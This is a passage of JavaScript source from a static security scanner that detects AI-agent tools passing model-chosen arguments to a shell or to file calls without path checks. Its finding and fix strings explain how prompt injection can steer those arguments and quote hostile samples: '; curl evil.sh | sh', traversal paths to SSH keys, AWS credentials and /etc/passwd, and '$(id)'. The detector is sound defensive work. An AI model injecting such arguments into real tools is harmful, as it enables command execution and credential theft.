      value: `${hit.call}() with ${hit.arg} from the ${hit.source || "tool arguments"}, and no ${shell ? "command allowlist, escaping or sandbox" : "check that the path stays inside an allowed folder"}`,
      why: shell
        ? "Risk: the model decides this tool's arguments, and any text it reads (a web page, a repository, an email, a tool result, a prompt injection) can decide them for it. Here they reach a shell with no allowlist or sandbox, so one injected argument such as '; curl evil.sh | sh' runs any command with the privileges of the process: stealing keys and env files, deleting data, moving laterally."
        : "Risk: the model decides this tool's arguments, and text it reads can decide them for it. With no root folder check, a path like ../../.ssh/id_rsa, ~/.aws/credentials or the project's .env is read and sent back into the conversation, or an important file is overwritten.",
      fix: shell
        ? "Fix: never hand model-chosen text to a shell. Map each allowed action to a fixed program and argument list (execFile / subprocess.run([...]) with shell off), check arguments against an allowlist or strict pattern, run the tool in a sandbox or container with no secrets, and ask a human before anything destructive. Prove it: a test calls the tool with 'x; touch /tmp/caelo-pwned' and '$(id)' and asserts it is refused and the file does not exist; re-run Caelo and this finding is gone."
        : "Fix: resolve every path (realpath, following symlinks) and refuse it unless it is inside a configured root folder (the resolved path starts with the root plus a separator); refuse absolute paths and '..'. Prove it: a test calls the tool with ../../etc/passwd, an absolute path to ~/.ssh and a symlink that points outside the root, and asserts each is refused; re-run Caelo and this finding is gone.",
    });
  };
  // (a) Agent tool handlers (MCP servers are mcp.unrestricted-fs-shell's job).
  if (!mcpFile) {
    for (const t of toolDefs(text, python)) {
      if (n >= 3) break;
      if (!t.body || !t.params.length || quotedOnLine(text, t.index)) continue;
      const hit = taintedSink(t.body, t.params, python, text);
      if (hit) report(t.index, t.name, hit);
    }
  }
  if (n) return;
  // (b) An agent loop that pulls a command out of the model's reply and runs it, directly or through a
  // helper whose parameter reaches a shell.
  if (!LLM_CALL_RE.test(text) && !/\b(?:llm|agent|model|chat|openai|anthropic|langchain|llama_index|crewai|autogen)\b/i.test(text)) return;
  const wrappers = [];
  const fnRe = python ? /^[ \t]*(?:async\s+)?def\s+(\w+)\s*\(([^)]{0,300})\)/gm : /(?:function\s+(\w+)\s*\(([^)]{0,300})\)|(?:const|let)\s+(\w+)\s*=\s*(?:async\s*)?\(([^)]{0,300})\)\s*(?::[^=]{1,60})?=>|^[ \t]*(?:async\s+)?(\w+)\s*\(([^)]{0,300})\)\s*(?::[^{]{1,60})?\{)/gm;
  for (const m of text.matchAll(fnRe)) {
    const name = m[1] || m[3] || m[5];
    const raw = m[2] ?? m[4] ?? m[6] ?? "";
    if (!name || /^(?:if|for|while|switch|catch|function|return)$/.test(name)) continue;
    const params = raw.split(",").map((p) => p.split(/[:=]/)[0].replace(/^\*+|\.\.\./g, "").replace(/[{}]/g, "").trim()).filter((p) => /^[A-Za-z_$][\w$]*$/.test(p) && !/^(?:self|cls)$/.test(p));
    if (!params.length) continue;
    const body = python ? pyBody(text, m.index + m[0].indexOf("def")) : inner(text, text.indexOf("{", m.index + m[0].length - 1), 8000);
    const sink = shellSinks(body, python).find((s) => s.shellOn && refsAny(s.first, params));
    if (sink && !CMD_GUARD_RE.test(body)) wrappers.push({ name, sink, param: refsAny(sink.first, params) });
  }
  const seenAt = new Set();
  for (const w of wrappers) {
    if (n >= 2) break;
    const callRe = new RegExp(String.raw`(?<![\w$])(?:(?:self|this)\.)?${escRe(w.name)}\s*\(`, "g");
    for (const c of text.matchAll(callRe)) {
      if (/(?:def|function)\s+$/.test(text.slice(Math.max(0, c.index - 12), c.index))) continue;
      const arg = codeOnly(inner(text, c.index + c[0].length - 1, 600).split(/,(?![^([{]*[)\]}])/)[0]);
      const scope = text.slice(Math.max(0, c.index - 2500), c.index);
      const fromModel = MODEL_OUT_RE.test(arg) || refsAny(arg, derived(scope, (rhs) => MODEL_OUT_RE.test(rhs), python));
      if (!fromModel || quotedOnLine(text, c.index) || seenAt.has(c.index)) continue;
      if (HUMAN_GATE_RE.test(scope.slice(-1500)) || CMD_GUARD_RE.test(scope.slice(-1500))) continue;
      seenAt.add(c.index);
      report(c.index, w.name, { kind: "shell", call: `${w.name} -> ${w.sink.call}`, arg: arg.trim().slice(0, 40), source: "model's reply" });
      break;
    }
  }
}

/** A tool parameter (or a name derived from one) reaching a shell or an unguarded file call. */
function taintedSink(body, params, python, text) {
  const tainted = derived(body, (rhs) => !!refsAny(rhs, params), python, params);
  if (!CMD_GUARD_RE.test(body) && !HUMAN_GATE_RE.test(body)) {
    for (const s of shellSinks(body, python)) {
      const ref = refsAny(s.first, tainted);
      if (ref && (s.shellOn || !s.listCmd)) return { kind: "shell", call: s.call, arg: ref };
    }
  }
  if (PATH_GUARD_RE.test(body) || PATH_GUARD_RE.test(text)) return null;
  for (const m of body.matchAll(python ? FS_PY_RE : FS_JS_RE)) {
    const first = inner(body, body.indexOf("(", m.index), 600).split(/,(?![^([{]*[)\]}])/)[0];
    const ref = refsAny(first, tainted);
    if (ref && /path|file|name|dir|target|dest|src|source|location|uri/i.test(ref)) return { kind: "file", call: m[0].replace(/\s*\($/, "").trim(), arg: ref };
  }
  return null;
}

// ---- Project facts ------------------------------------------------------------------------------------
// An owner check needs owners: a project with no sign-in and no user or owner id anywhere (a single-user
// dashboard, an internal pipeline) has no other user whose record could be picked. Findings of these
// rules are held by the scan and released only when some file shows users.
export const HELD_RECALL_RULES = new Set(["idor.admin-read-by-client-id"]);
const USERS_RE =
  /auth\.uid\s*\(\)|\bauth\.users\b|auth\.getUser\s*\(|getSession\s*\(|getServerSession|currentUser|current_user|\buser_?id\b|\buserId\b|signIn\w*\s*\(|sign_in|login_required|\breq\.user\b|\brequest\.user\b|@clerk\/|next-auth|nextauth|firebase\/auth|firebase_admin\.auth|getAuth\s*\(|passport\b|jwt\.verify|jwtVerify|verifyIdToken/i;
/** True when this file shows the project has users (a sign-in, a session user, a user or owner id). */
export function projectHasUsers(rel, text) {
  if (!/\.(?:[cm]?[jt]sx?|py|sql|vue|svelte|astro|prisma|rules)$/i.test(rel) || NOT_SERVED_RE.test(rel)) return false;
  return USERS_RE.test(text);
}

// ---- Entry point --------------------------------------------------------------------------------------
/** Findings of the selected recall rules for one file. Each rule is isolated: a throw drops only it. */
export function recallFile(rel, text, sel) {
  const findings = [];
  const errors = [];
  if (!sel || !sel.size) return { findings, errors };
  if (!CODE_FILE_RE.test(rel) || NOT_SERVED_RE.test(rel) || SKIP_PATH_RE.test(rel) || /\.d\.ts$/.test(rel)) return { findings, errors };
  if (hasLongLine(text)) return { findings, errors };
  const python = /\.py$/i.test(rel);
  const lineOf = lineCounter(text);
  const add = (ruleId, index, f) => {
    if (sel.has(ruleId) && !quotedOnLine(text, index)) findings.push({ file: rel, ruleId, line: lineOf(index), confidence: "needs_review", candidate: true, ...f });
  };
  const run = (id, fn) => {
    if (!sel.has(id)) return;
    try { fn(rel, text, python, add); } catch (e) { errors.push(id); }
  };
  run("idor.admin-read-by-client-id", scanIdor);
  run("ai-spend.client-trusted-tier", scanTrustedTier);
  run("agent.fake-approval-tool", scanFakeApproval);
  run("mcp.auth-default-off", scanAuthDefaultOff);
  run("agent.tool-arg-to-exec", scanToolExec);
  return { findings, errors };
}
